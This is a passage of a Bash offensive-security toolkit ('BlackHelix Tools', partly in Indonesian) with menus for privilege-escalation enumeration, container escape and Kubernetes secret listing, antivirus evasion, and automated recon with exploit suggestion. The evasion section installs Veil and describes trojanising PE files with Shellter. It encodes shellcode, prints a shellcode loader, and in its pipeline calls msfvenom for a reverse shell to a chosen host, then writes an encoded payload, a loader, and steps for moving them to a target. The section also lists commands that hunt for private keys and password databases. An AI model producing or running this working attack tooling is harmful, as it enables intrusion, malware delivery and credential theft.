                    echo -e "${YELLOW}Total packages: $(rpm -qa 2>/dev/null | wc -l)${NC}"
                fi
                echo ""
                echo -e "${YELLOW}Recommendation:${NC}"
                echo "  sudo apt-get update && sudo apt-get upgrade -y (patch known vulns)"
                echo "  searchsploit untuk mencari exploit berdasarkan versi"
                pause
                ;;
            8)
                echo ""
                echo -e "${YELLOW}=== AUTO PRIVESC PIPELINE ===${NC}"
                echo -e "${YELLOW}Running comprehensive privilege escalation check...${NC}"
                echo ""
                local report_file="$BH_DIR/output/privesc_report.txt"
                echo "===========================================" > "$report_file"
                echo " PRIVESC REPORT - $(date)" >> "$report_file"
                echo "===========================================" >> "$report_file"
                echo "" >> "$report_file"

                echo -e "${GREEN}[1/8]${NC} System information..."
                uname -a >> "$report_file"
                echo "" >> "$report_file"

                echo -e "${GREEN}[2/8]${NC} User & group enumeration..."
                id >> "$report_file" 2>/dev/null
                whoami >> "$report_file" 2>/dev/null
                echo "Users:" >> "$report_file"
                cat /etc/passwd 2>/dev/null | grep -v "nologin\|false" >> "$report_file"
                echo "" >> "$report_file"

                echo -e "${GREEN}[3/8]${NC} Sudo permissions..."
                sudo -l >> "$report_file" 2>/dev/null
                echo "" >> "$report_file"

                echo -e "${GREEN}[4/8]${NC} SUID binaries..."
                find / -perm -4000 -type f 2>/dev/null >> "$report_file"
                echo "" >> "$report_file"

                echo -e "${GREEN}[5/8]${NC} Capabilities..."
                getcap -r / 2>/dev/null >> "$report_file"
                echo "" >> "$report_file"

                echo -e "${GREEN}[6/8]${NC} Writable cron jobs..."
                ls -la /etc/cron* 2>/dev/null >> "$report_file"
                cat /etc/crontab 2>/dev/null >> "$report_file"
                echo "" >> "$report_file"

                echo -e "${GREEN}[7/8]${NC} Network connections..."
                ss -tlnp 2>/dev/null >> "$report_file"
                echo "" >> "$report_file"

                echo -e "${GREEN}[8/8]${NC} Interesting files..."
                find / -type f \( -name "*.key" -o -name "*.pem" -o -name "id_rsa" -o -name "*.db" -o -name "*.kdbx" \) 2>/dev/null | head -20 >> "$report_file"

                echo -e "${GREEN}Report saved: $report_file${NC}"
                echo -e "${YELLOW}View report? (y/N): ${NC}"
                read -r view_rpt
                [[ "$view_rpt" == "y" || "$view_rpt" == "Y" ]] && cat "$report_file"
                pause
                ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

# ══════════════════════════════════════════════════════════════
# CAT 21: CONTAINER — Docker & Kubernetes Security
# ══════════════════════════════════════════════════════════════
show_hacker_cat21() {
    while true; do
        banner
        header " CAT 21 — CONTAINER SECURITY (6 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Docker Enum        — Docker container enumeration"
        echo -e "${RED}  2)${NC} Docker Escape       — Container escape techniques"
        echo -e "${RED}  3)${NC} CDK                — Container defense toolkit"
        echo -e "${RED}  4)${NC} Grype              — Container vulnerability scanner"
        echo -e "${RED}  5)${NC} Kubectl Enum       — Kubernetes cluster enumeration"
        echo -e "${RED}  6)${NC} Auto Container     — Full container security check"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1)
                echo ""
                echo -e "${YELLOW}=== DOCKER ENUMERATION ===${NC}"
                echo -e "${GREEN}[1] Check if in container${NC}"
                cat /proc/1/cgroup 2>/dev/null | grep -qi "docker" && echo -e "${RED}[!] YOU ARE IN A DOCKER CONTAINER${NC}" || echo -e "${GREEN}[+] Not in a container (or no access)${NC}"
                echo ""
                echo -e "${GREEN}[2] Docker socket${NC}"
                ls -la /var/run/docker.sock 2>/dev/null && echo -e "${RED}[!] Docker socket is exposed! Potential escape.${NC}" || echo -e "${GREEN}[-] No docker socket${NC}"
                echo ""
                echo -e "${GREEN}[3] Docker binary${NC}"
                which docker 2>/dev/null && echo -e "${GREEN}[+] Docker binary available${NC}" || echo -e "${GREEN}[-] No docker binary${NC}"
                echo ""
                echo -e "${GREEN}[4] Container capabilities${NC}"
                cat /proc/self/status 2>/dev/null | grep -i "cap" | head -5
                echo ""
                echo -e "${GREEN}[5] Images & containers${NC}"
                docker images 2>/dev/null | head -10
                docker ps -a 2>/dev/null | head -10
                pause
                ;;
            2)
                echo ""
                echo -e "${YELLOW}=== DOCKER ESCAPE TECHNIQUES ===${NC}"
                echo -e "${GREEN}[1] Socket mount escape${NC}"
                echo "  docker run -v /:/host -it alpine chroot /host"
                echo ""
                echo -e "${GREEN}[2] Capabilities escape (SYS_ADMIN)${NC}"
                echo "  mount -t cgroup -o memory cgroup /tmp/cgroup && mkdir /tmp/cgroup/x"
                echo "  echo 1 > /tmp/cgroup/x/notify_on_release"
                echo "  host_path=\$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)"
                echo "  echo \"\$host_path/cmd\" > /tmp/cgroup/release_agent"
                echo ""
                echo -e "${GREEN}[3] Privileged container${NC}"
                echo "  fdisk -l | grep -E '^/dev/sd[a-z]'"
                echo "  dd if=/dev/sda1 of=/tmp/host_fs.img"
                echo "  mount -t ext4 /tmp/host_fs.img /mnt"
                echo ""
                echo -e "${GREEN}[4] Docker socket from container${NC}"
                echo '  curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json'
                echo "  docker -H unix:///var/run/docker.sock run -v /:/host -it alpine"
                echo ""
                echo -e "${GREEN}[5] Container escape checklist${NC}"
                echo "  Check: --privileged, --cap-add=SYS_ADMIN, /var/run/docker.sock"
                echo "  Check: --pid=host, --net=host, --security-opt apparmor=unconfined"
                pause
                ;;
            3)
                install_if_missing "cdk" 2>/dev/null
                echo ""
                echo -e "${YELLOW}=== CDK — Container Defense Toolkit ===${NC}"
                echo -e "${YELLOW}CDK is a container security tool for escape, scanning, and exploitation${NC}"
                echo ""
                echo -ne "${GREEN}[->]${NC} Download CDK? (y/N): "
                read -r cdk_dl
                [[ "$cdk_dl" == "y" || "$cdk_dl" == "Y" ]] && {
                    curl -s -L "https://github.com/cdk-team/CDK/releases/latest/download/cdk_linux_amd64" -o "$BH_DIR/output/cdk" 2>/dev/null
                    chmod +x "$BH_DIR/output/cdk"
                    echo -e "${GREEN}Downloaded: $BH_DIR/output/cdk${NC}"
                    echo -e "${YELLOW}Usage:${NC}"
                    echo "  ./cdk evaluate (scan container)"
                    echo "  ./cdk escape (auto escape)"
                    echo "  ./cdk run (exploit modules)"
                }
                pause
                ;;
            4)
                echo ""
                echo -e "${YELLOW}=== GRYPE — Container Vulnerability Scanner ===${NC}"
                echo -ne "${GREEN}[->]${NC} Image name (ex: nginx:latest): "
                read -r grype_img
                [[ -z "$grype_img" ]] && { warning "Batal"; continue; }
                install_if_missing "grype" 2>/dev/null
                grype "$grype_img" -o json --file "$BH_DIR/output/grype_scan.json" 2>&1 | tail -20
                echo -e "${GREEN}Report: $BH_DIR/output/grype_scan.json${NC}"
                pause
                ;;
            5)
                echo ""
                echo -e "${YELLOW}=== KUBECTL ENUMERATION ===${NC}"
                if command -v kubectl &>/dev/null; then
                    echo -e "${GREEN}[1] Cluster info${NC}"
                    kubectl cluster-info 2>&1 | head -10
                    echo ""
                    echo -e "${GREEN}[2] Nodes${NC}"
                    kubectl get nodes 2>&1
                    echo ""
                    echo -e "${GREEN}[3] Pods${NC}"
                    kubectl get pods --all-namespaces 2>&1 | head -20
                    echo ""
                    echo -e "${GREEN}[4] Services${NC}"
                    kubectl get services --all-namespaces 2>&1 | head -20
                    echo ""
                    echo -e "${GREEN}[5] Secrets${NC}"
                    kubectl get secrets --all-namespaces 2>&1 | head -10
                    echo ""
                    echo -e "${GREEN}[6] RBAC${NC}"
                    kubectl get roles,clusterroles 2>&1 | head -10
                    echo ""
                    echo -e "${GREEN}[7] Pod security policies${NC}"
                    kubectl get psp 2>&1 | head -10
                else
                    echo -e "${RED}[-] kubectl not found. Install:${NC}"
                    echo "  curl -LO https://dl.k8s.io/release/v1.28.0/bin/linux/amd64/kubectl"
                    echo "  chmod +x kubectl && sudo mv kubectl /usr/local/bin/"
                    echo ""
                    echo -e "${YELLOW}K8s enumeration commands (manual):${NC}"
                    echo "  curl -sk https://K8S_API_SERVER/api/v1/namespaces/default/pods"
                    echo "  kubectl --token=TOKEN get secrets"
                    echo "  kubectl auth can-i --list"
                fi
                pause
                ;;
            6)
                echo ""
                echo -e "${YELLOW}=== AUTO CONTAINER SECURITY CHECK ===${NC}"
                echo -e "${YELLOW}Running comprehensive container security check...${NC}"
                echo ""
                local cont_report="$BH_DIR/output/container_report.txt"
                echo "Container Security Report - $(date)" > "$cont_report"
                echo "===========================================" >> "$cont_report"
                echo "" >> "$cont_report"

                echo -e "${GREEN}[1] Container detection${NC}"
                cat /proc/1/cgroup 2>/dev/null | head -5 >> "$cont_report"
                grep -qi "docker\|kubepods" /proc/1/cgroup 2>/dev/null && echo "IN CONTAINER" >> "$cont_report" || echo "NOT IN CONTAINER / HOST" >> "$cont_report"

                echo -e "${GREEN}[2] Docker socket${NC}"
                ls -la /var/run/docker.sock 2>/dev/null >> "$cont_report"

                echo -e "${GREEN}[3] Privilege check${NC}"
                cat /proc/self/status 2>/dev/null | grep -i "capeff\|capeffect" >> "$cont_report"

                echo -e "${GREEN}[4] Mounts${NC}"
                mount 2>/dev/null | head -20 >> "$cont_report"

                echo -e "${GREEN}[5] Network${NC}"
                ip addr 2>/dev/null | head -20 >> "$cont_report"
                cat /etc/hosts 2>/dev/null >> "$cont_report"

                echo -e "${GREEN}[6] Docker images (if available)${NC}"
                docker images 2>/dev/null >> "$cont_report"

                echo -e "${GREEN}[7] Environment variables${NC}"
                env | grep -i "key\|secret\|token\|pass\|cert" >> "$cont_report" 2>/dev/null

                echo -e "${GREEN}Report: $cont_report${NC}"
                pause
                ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

# ══════════════════════════════════════════════════════════════
# CAT 22: EVASION — AV Bypass & Evasion
# ══════════════════════════════════════════════════════════════
show_hacker_cat22() {
    while true; do
        banner
        header " CAT 22 — EVASION (6 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Shellter           — PE shellcode injector & AV evasion"
        echo -e "${RED}  2)${NC} Veil Framework     — Generate AV-evading payloads"
        echo -e "${RED}  3)${NC} Sandbox Detect     — Check if running in analysis sandbox"
        echo -e "${RED}  4)${NC} Encrypt Payload    — Encrypt & obfuscate shellcode"
        echo -e "${RED}  5)${NC} Process Hollowing  — Spawn process with injected code"
        echo -e "${RED}  6)${NC} Auto Evasion       — Full evasion pipeline"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1)
                install_if_missing "shellter" 2>/dev/null
                echo ""
                echo -e "${YELLOW}=== SHELLTER — PE Shellcode Injector ===${NC}"
                echo -e "${YELLOW}Shellter adalah tool untuk inject shellcode ke PE file${NC}"
                echo ""
                echo -e "${GREEN}Usage:${NC}"
                echo "  shellter"
                echo ""
                echo -e "${YELLOW}Steps:${NC}"
                echo "  1. Pilih PE file target (ex: putty.exe, winrar.exe)"
                echo "  2. Pilih mode stealth"
                echo "  3. Pilih payload (reverse shell atau custom)"
                echo "  4. Output = PE file yang sudah terinfeksi, AV-evading"
                echo ""
                echo -e "${YELLOW}Manual:${NC}"
                echo "  https://www.shellterproject.com/"
                pause
                ;;
            2)
                echo ""
                echo -e "${YELLOW}=== VEIL FRAMEWORK ===${NC}"
                echo -e "${YELLOW}Veil generates payloads that bypass common AV solutions${NC}"
                echo ""
                echo -ne "${GREEN}[->]${NC} Install Veil? (y/N): "
                read -r veil_inst
                [[ "$veil_inst" == "y" || "$veil_inst" == "Y" ]] && {
                    git clone https://github.com/Veil-Framework/Veil.git /tmp/veil 2>/dev/null
                    cd /tmp/veil && bash install.sh -c 2>/dev/null
                }
                echo ""
                echo -e "${GREEN}Usage:${NC}"
                echo "  veil"
                echo "  use 1 (Veil-Evasion)"
                echo "  list (lihat payloads)"
                echo "  use go/meterpreter/rev_tcp.py"
                echo "  set LHOST YOUR_IP"
                echo "  set LPORT 4444"
                echo "  generate"
                pause
                ;;
            3)
                echo ""
                echo -e "${YELLOW}=== SANDBOX DETECTION ===${NC}"
                echo -e "${YELLOW}Checking if current environment is a sandbox/VM...${NC}"
                echo ""
                echo -e "${GREEN}[1] VM detection${NC}"
                if grep -qi "hypervisor\|vmware\|virtualbox\|kvm\|qemu" /proc/cpuinfo 2>/dev/null; then
                    echo -e "${RED}[!] Possible VM/hypervisor detected!${NC}"
                else
                    echo -e "${GREEN}[+] No VM signs in CPU info${NC}"
                fi
                echo ""
                echo -e "${GREEN}[2] RAM check${NC}"
                local mem_total=$(free -m 2>/dev/null | awk '/Mem:/{print $2}')
                if [[ -n "$mem_total" && $mem_total -lt 2048 ]]; then
                    echo -e "${YELLOW}[!] Low memory: ${mem_total}MB (possible sandbox)${NC}"
                else
                    echo -e "${GREEN}[+] Memory: ${mem_total}MB${NC}"
                fi
                echo ""
                echo -e "${GREEN}[3] Disk check${NC}"
                local disk_total=$(df -h / 2>/dev/null | awk 'NR==2{print $2}')
                echo -e "  Disk: $disk_total"
                echo ""
                echo -e "${GREEN}[4] Debugger check${NC}"
                head -10 /proc/self/status 2>/dev/null | grep -i "tracerpid" | grep -qv "0" && echo -e "${RED}[!] Debugger detected!${NC}" || echo -e "${GREEN}[+] No debugger detected${NC}"
                echo ""
                echo -e "${GREEN}[5] Uptime check${NC}"
                local uptime_min=$(awk '{print int($1/60)}' /proc/uptime 2>/dev/null)
                [[ -n "$uptime_min" && $uptime_min -lt 10 ]] && echo -e "${YELLOW}[!] Uptime < 10 min (possible sandbox)${NC}" || echo -e "${GREEN}[+] Uptime: ${uptime_min} minutes${NC}"
                echo ""
                echo -e "${GREEN}[6] User accounts${NC}"
                local user_count=$(cat /etc/passwd 2>/dev/null | grep -c "/home\|/bash\|/zsh")
                [[ $user_count -lt 3 ]] && echo -e "${YELLOW}[!] Few user accounts (possible sandbox)${NC}" || echo -e "${GREEN}[+] $user_count user accounts${NC}"
                pause
                ;;
            4)
                echo ""
                echo -e "${YELLOW}=== ENCRYPT PAYLOAD ===${NC}"
                echo "  1) XOR encrypt shellcode"
                echo "  2) Base64 encode payload"
                echo "  3) AES encrypt payload"
                echo "  4) Generate polymorphic payload"
                echo ""
                echo -ne "${GREEN}[->]${NC} Pilih: "
                read -r enc_choice
                echo -ne "${GREEN}[->]${NC} Path file payload: "
                read -r enc_file
                [[ -z "$enc_file" || ! -f "$enc_file" ]] && { warning "File not found"; continue; }
                case $enc_choice in
                    1)
                        echo -ne "${GREEN}[->]${NC} XOR key (default: 0x41): "
                        read -r xor_key
                        [[ -z "$xor_key" ]] && xor_key="0x41"
                        python3 -c "
import sys
key = $xor_key
with open('$enc_file', 'rb') as f:
    data = f.read()
encoded = bytes([b ^ key for b in data])
with open('$BH_DIR/output/encoded_xor.bin', 'wb') as f:
    f.write(encoded)
print(f'Encoded: {len(encoded)} bytes -> $BH_DIR/output/encoded_xor.bin')
print(f'XOR key: {hex(key)}')
" 2>&1
                        ;;
                    2)
                        base64 -w0 "$enc_file" > "$BH_DIR/output/encoded_b64.txt" 2>/dev/null
                        echo -e "${GREEN}Encoded: $BH_DIR/output/encoded_b64.txt${NC}"
                        ;;
                    3)
                        python3 -c "
from cryptography.fernet import Fernet
key = Fernet.generate_key()
cipher = Fernet(key)
with open('$enc_file', 'rb') as f:
    data = f.read()
encrypted = cipher.encrypt(data)
with open('$BH_DIR/output/encrypted_aes.bin', 'wb') as f:
    f.write(encrypted)
with open('$BH_DIR/output/encryption_key.key', 'wb') as f:
    f.write(key)
print(f'Encrypted: {len(encrypted)} bytes')
print(f'Key: $BH_DIR/output/encryption_key.key')
" 2>&1 || echo -e "${RED}[-] cryptography not installed. sudo pip3 install cryptography${NC}"
                        ;;
                    4)
                        echo -e "${YELLOW}Generating polymorphic variant...${NC}"
                        python3 -c "
import random, string
with open('$enc_file', 'rb') as f:
    data = f.read()
# Simple polymorphic: XOR with random key, prepend decoder stub
key = random.randint(1, 255)
encoded = bytes([b ^ key for b in data])
stub = f'''#!/usr/bin/env python3
import sys
key = {key}
data = {list(encoded)}
sys.stdout.buffer.write(bytes([b ^ key for b in data]))
'''
with open('$BH_DIR/output/polymorphic_payload.py', 'w') as f:
    f.write(stub)
print(f'Polymorphic payload: $BH_DIR/output/polymorphic_payload.py')
print(f'Key: {key}')
" 2>&1
                        ;;
                esac
                pause
                ;;
            5)
                echo ""
                echo -e "${YELLOW}=== PROCESS HOLLOWING ===${NC}"
                echo -e "${YELLOW}Process hollowing = inject shellcode ke proses legitimate${NC}"
                echo ""
                echo -e "${GREEN}Python implementation:${NC}"
                echo '  ```python'
                echo '  import ctypes, sys'
                echo '  # Shellcode (msfvenom -p windows/x64/shell_reverse_tcp ...)'
                echo '  shellcode = b"\xfc\x48\x83..."'
                echo '  # Allocate, write, execute'
                echo '  ctypes.windll.kernel32.VirtualAlloc.restype = ctypes.c_void_p'
                echo '  ptr = ctypes.windll.kernel32.VirtualAlloc(None, len(shellcode), 0x3000, 0x40)'
                echo '  ctypes.windll.kernel32.RtlMoveMemory(ptr, shellcode, len(shellcode))'
                echo '  ctypes.windll.kernel32.CreateThread(None, 0, ptr, None, 0, None)'
                echo '  ctypes.windll.kernel32.WaitForSingleObject(ptr, -1)'
                echo '  ```'
                echo ""
                echo -e "${YELLOW}Tools:${NC}"
                echo "  msfvenom -p windows/x64/shell_reverse_tcp LHOST=YOUR_IP LPORT=4444 -f c"
                echo "  https://github.com/secretsquirrel/SigThief"
                echo "  https://github.com/optiv/ScareCrow"
                pause
                ;;
            6)
                echo ""
                echo -e "${YELLOW}=== AUTO EVASION PIPELINE ===${NC}"
                echo -ne "${GREEN}[->]${NC} LHOST (IP kamu): "
                read -r ev_lhost
                echo -ne "${GREEN}[->]${NC} LPORT: "
                read -r ev_lport
                [[ -z "$ev_lhost" || -z "$ev_lport" ]] && { warning "Batal"; continue; }
                echo ""
                echo -e "${YELLOW}Generating evasive payload...${NC}"

                echo -e "${GREEN}[1/4]${NC} Generate base shellcode..."
                msfvenom -p linux/x64/shell_reverse_tcp LHOST="$ev_lhost" LPORT="$ev_lport" -f raw -o "$BH_DIR/output/evasion_shellcode.bin" 2>/dev/null
                echo -e "${GREEN}[2/4]${NC} XOR encrypt..."
                local xor_key=$((RANDOM % 255 + 1))
                python3 -c "
import sys
key = $xor_key
with open('$BH_DIR/output/evasion_shellcode.bin', 'rb') as f:
    data = f.read()
encoded = bytes([b ^ key for b in data])
with open('$BH_DIR/output/evasion_encoded.bin', 'wb') as f:
    f.write(encoded)
" 2>/dev/null
                echo -e "${GREEN}[3/4]${NC} Generate loader..."
                cat > "$BH_DIR/output/evasion_loader.py" << 'EVLOADER'
import sys, ctypes, base64
key = KEY_PLACEHOLDER
with open(sys.argv[1], 'rb') as f:
    enc = f.read()
shellcode = bytes([b ^ key for b in enc])
ptr = ctypes.windll.kernel32.VirtualAlloc(None, len(shellcode), 0x3000, 0x40)
ctypes.windll.kernel32.RtlMoveMemory(ptr, shellcode, len(shellcode))
ctypes.windll.kernel32.CreateThread(None, 0, ptr, None, 0, None)
ctypes.windll.kernel32.WaitForSingleObject(ptr, -1)
EVLOADER
                sed -i "s/KEY_PLACEHOLDER/$xor_key/" "$BH_DIR/output/evasion_loader.py"
                echo -e "${GREEN}[4/4]${NC} Output files:"
                echo "  Shellcode: $BH_DIR/output/evasion_shellcode.bin"
                echo "  Encoded:   $BH_DIR/output/evasion_encoded.bin"
                echo "  Loader:    $BH_DIR/output/evasion_loader.py"
                echo "  XOR key:   $xor_key"
                echo ""
                echo -e "${YELLOW}Transfer ke target:${NC}"
                echo "  python3 -m http.server 8080"
                echo "  (di target) python3 evasion_loader.py evasion_encoded.bin"
                pause
                ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

# ══════════════════════════════════════════════════════════════
# AUTO-RECON PIPELINE — Scan → Vuln Detect → Exploit Suggest
# ══════════════════════════════════════════════════════════════
run_auto_recon() {
    banner
    header "AUTO RECON PIPELINE"
    echo ""
    echo -e "${YELLOW}Full pipeline:${NC}"
    echo -e "  ${GREEN}[1]${NC} Live host discovery"
    echo -e "  ${GREEN}[2]${NC} Port scanning"
    echo -e "  ${GREEN}[3]${NC} Service fingerprinting"
    echo -e "  ${GREEN}[4]${NC} Vulnerability detection"
    echo -e "  ${GREEN}[5]${NC} Exploit suggestion"
    echo -e "  ${GREEN}[6]${NC} Report generation"
    echo ""
    echo -ne "${GREEN}[->]${NC} Target IP / CIDR (ex: 192.168.1.0/24): "
    read -r recon_target
    [[ -z "$recon_target" ]] && { warning "Batal"; return; }

    local recon_dir="$BH_DIR/output/recon_$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$recon_dir"
    echo ""
    echo -e "${YELLOW}Output directory: $recon_dir${NC}"
    echo ""

    # Phase 1: Live host discovery
    echo -e "${CYAN}╔═══════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║${NC}  ${BOLD}${YELLOW}PHASE 1: Live Host Discovery${NC}                    ${CYAN}║${NC}"
    echo -e "${CYAN}╚═══════════════════════════════════════════════════╝${NC}"
    echo ""
    if echo "$recon_target" | grep -q "/"; then
        echo -e "${YELLOW}Scanning $recon_target for live hosts...${NC}"
        nmap -sn -T4 "$recon_target" -oG "$recon_dir/live_hosts.gnmap" 2>/dev/null
        local live_hosts=$(grep "Status: Up" "$recon_dir/live_hosts.gnmap" | wc -l)
        grep "Status: Up" "$recon_dir/live_hosts.gnmap" | while read -r line; do
            echo -e "  ${GREEN}[+]${NC} $(echo "$line" | awk '{print $2}')"
        done
        echo -e "${GREEN}[+] $live_hosts live hosts found${NC}"
    else
        echo -e "${YELLOW}Single target: $recon_target${NC}"
        ping -c 1 -W 2 "$recon_target" &>/dev/null && echo -e "  ${GREEN}[+] Host is alive${NC}" || echo -e "  ${YELLOW}[!] Host may be down or blocking ping${NC}"
        echo "$recon_target" > "$recon_dir/live_hosts.txt"
    fi
    echo ""

    # Phase 2: Port scanning
    echo -e "${CYAN}╔═══════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║${NC}  ${BOLD}${YELLOW}PHASE 2: Port Scanning${NC}                           ${CYAN}║${NC}"
    echo -e "${CYAN}╚═══════════════════════════════════════════════════╝${NC}"
    echo ""
    echo -e "${YELLOW}Scanning top 1000 ports...${NC}"
    if echo "$recon_target" | grep -q "/"; then
        local targets=$(grep "Status: Up" "$recon_dir/live_hosts.gnmap" 2>/dev/null | awk '{print $2}' | head -5)
    else
        local targets="$recon_target"
    fi
    for host in $targets; do
        echo -e "  ${YELLOW}[>]${NC} Scanning $host..."
        nmap -sV -sC -T4 --top-ports 1000 -oN "$recon_dir/ports_$host.txt" -oX "$recon_dir/ports_$host.xml" "$host" 2>/dev/null
        local open_ports=$(grep "^[0-9]" "$recon_dir/ports_$host.txt" | wc -l)
        echo -e "    ${GREEN}[+] $open_ports open ports${NC}"
        grep "^[0-9]" "$recon_dir/ports_$host.txt" | head -20
    done
    echo ""

    # Phase 3: Service detection
    echo -e "${CYAN}╔═══════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║${NC}  ${BOLD}${YELLOW}PHASE 3: Service Fingerprinting${NC}                    ${CYAN}║${NC}"
    echo -e "${CYAN}╚═══════════════════════════════════════════════════╝${NC}"
    echo ""
    for host in $targets; do
        echo -e "  ${YELLOW}[>]${NC} Services on $host:"
        grep "^[0-9]" "$recon_dir/ports_$host.txt" 2>/dev/null | while read -r line; do
            local port=$(echo "$line" | awk '{print $1}')
            local service=$(echo "$line" | awk '{print $3}')
            local version=$(echo "$line" | awk '{print $4, $5, $6, $7, $8, $9, $10}')
            echo -e "    ${GREEN}$port${NC} → $service $version"
        done
    done
    echo ""

    # Phase 4: Vulnerability detection
    echo -e "${CYAN}╔═══════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║${NC}  ${BOLD}${YELLOW}PHASE 4: Vulnerability Detection${NC}                   ${CYAN}║${NC}"
    echo -e "${CYAN}╚═══════════════════════════════════════════════════╝${NC}"
    echo ""
    for host in $targets; do
        echo -e "  ${YELLOW}[>]${NC} Running vuln scripts on $host..."
        nmap -sV --script vuln -T4 -oN "$recon_dir/vuln_$host.txt" "$host" 2>/dev/null &
    done
    wait
    for host in $targets; do
        if [[ -f "$recon_dir/vuln_$host.txt" ]]; then
            local vuln_count=$(grep -c "CVE-\|VULNERABLE\|vulnerable\|HIGH\|CRITICAL" "$recon_dir/vuln_$host.txt" 2>/dev/null)
            echo -e "  ${GREEN}[+] $host: $vuln_count potential vulnerabilities found${NC}"
            grep -B2 -A2 "CVE-\|VULNERABLE" "$recon_dir/vuln_$host.txt" 2>/dev/null | head -30
        fi
    done
    echo ""

    # Phase 5: Exploit suggestion
    echo -e "${CYAN}╔═══════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║${NC}  ${BOLD}${YELLOW}PHASE 5: Exploit Suggestion${NC}                       ${CYAN}║${NC}"
    echo -e "${CYAN}╚═══════════════════════════════════════════════════╝${NC}"
    echo ""
    for host in $targets; do
        echo -e "  ${YELLOW}[>]${NC} Searching exploits for $host..."
        local services=$(grep "^[0-9]" "$recon_dir/ports_$host.txt" 2>/dev/null | awk '{print $3, $4, $5}' | sort -u)
        echo "$services" | while read -r svc; do
            [[ -z "$svc" ]] && continue
            local svc_name=$(echo "$svc" | awk '{print $1}')
            local svc_ver=$(echo "$svc" | awk '{print $2, $3}')
            [[ -z "$svc_name" ]] && continue
            echo -e "    ${YELLOW}Searching $svc_name $svc_ver...${NC}"
            install_if_missing "searchsploit" 2>/dev/null
            searchsploit "$svc_name $svc_ver" 2>/dev/null | head -5
        done
    done
    echo ""

    # Phase 6: Report generation
    echo -e "${CYAN}╔═══════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║${NC}  ${BOLD}${YELLOW}PHASE 6: Report Generation${NC}                        ${CYAN}║${NC}"
    echo -e "${CYAN}╚═══════════════════════════════════════════════════╝${NC}"
    echo ""
    local report_file="$recon_dir/report.html"
    _generate_recon_report "$report_file" "$recon_target" "$recon_dir"
    echo -e "${GREEN}[+] Report generated: $report_file${NC}"
    echo ""
    echo -e "${GREEN}═══ RECON COMPLETE ═══${NC}"
    echo -e "  ${GREEN}Output: $recon_dir${NC}"
    echo -e "  ${GREEN}Report: $report_file${NC}"
    pause
}

_generate_recon_report() {
    local report_file="$1"
    local target="$2"
    local recon_dir="$3"

    local host_count=0
    local port_count=0
    local vuln_count=0

    for f in "$recon_dir"/ports_*.txt; do
        [[ -f "$f" ]] && port_count=$((port_count + $(grep -c "^[0-9]" "$f" 2>/dev/null)))
    done
    for f in "$recon_dir"/vuln_*.txt; do
        [[ -f "$f" ]] && vuln_count=$((vuln_count + $(grep -c "CVE-\|VULNERABLE" "$f" 2>/dev/null)))
    done
    for f in "$recon_dir"/live_hosts.gnmap; do
        [[ -f "$f" ]] && host_count=$(grep -c "Status: Up" "$f" 2>/dev/null)
    done
    [[ $host_count -eq 0 ]] && host_count=1

    cat > "$report_file" << REPORT
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>BlackHelix Recon Report — $target</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:#0a0a0a;color:#ccc;font-family:'Courier New',monospace;padding:20px}
h1{color:#ff3333;font-size:2em;border-bottom:2px solid #ff3333;padding-bottom:10px;margin-bottom:20px}
h2{color:#ff6666;margin:20px 0 10px}
.summary{display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:10px;margin:20px 0}
.card{background:#1a1a1a;padding:15px;border:1px solid #333;text-align:center}
.card .num{font-size:2em;color:#0f0}
.card .label{color:#888;font-size:0.8em}
pre{background:#111;padding:10px;border:1px solid #333;overflow-x:auto;max-height:300px;margin:5px 0}
.footer{text-align:center;color:#555;margin-top:40px;padding-top:20px;border-top:1px solid #333}
.port{display:inline-block;background:#1a1a1a;padding:5px 10px;margin:3px;border:1px solid #444}
.vuln{color:#ff4444}
</style>
</head>
<body>
<h1>🔴 BlackHelix Recon Report</h1>
<p>Target: <strong>$target</strong></p>
<p>Date: $(date)</p>
<div class="summary">
<div class="card"><div class="num">$host_count</div><div class="label">Live Hosts</div></div>
<div class="card"><div class="num">$port_count</div><div class="label">Open Ports</div></div>
<div class="card"><div class="num">$vuln_count</div><div class="label">Vulnerabilities</div></div>
</div>
REPORT

    for f in "$recon_dir"/ports_*.txt; do
        [[ ! -f "$f" ]] && continue
        local host=$(basename "$f" | sed 's/ports_//;s/\.txt//')
        echo "<h2>Host: $host</h2>" >> "$report_file"
        echo "<h3>Open Ports</h3>" >> "$report_file"
        echo "<pre>" >> "$report_file"
        cat "$f" >> "$report_file" 2>/dev/null
        echo "</pre>" >> "$report_file"
    done

    for f in "$recon_dir"/vuln_*.txt; do
        [[ ! -f "$f" ]] && continue
        local host=$(basename "$f" | sed 's/vuln_//;s/\.txt//')
        echo "<h2>Vulnerabilities — $host</h2>" >> "$report_file"
        echo "<pre class='vuln'>" >> "$report_file"
        grep -B2 -A2 "CVE-\|VULNERABLE" "$f" 2>/dev/null >> "$report_file"
        echo "</pre>" >> "$report_file"
    done

    echo "<div class='footer'>Generated by BlackHelix Tools — KALI-LINUX IS HERE</div>" >> "$report_file"
    echo "</body></html>" >> "$report_file"
}

# ══════════════════════════════════════════════════════════════
# BLUE TEAM ADDITIONS
# ══════════════════════════════════════════════════════════════
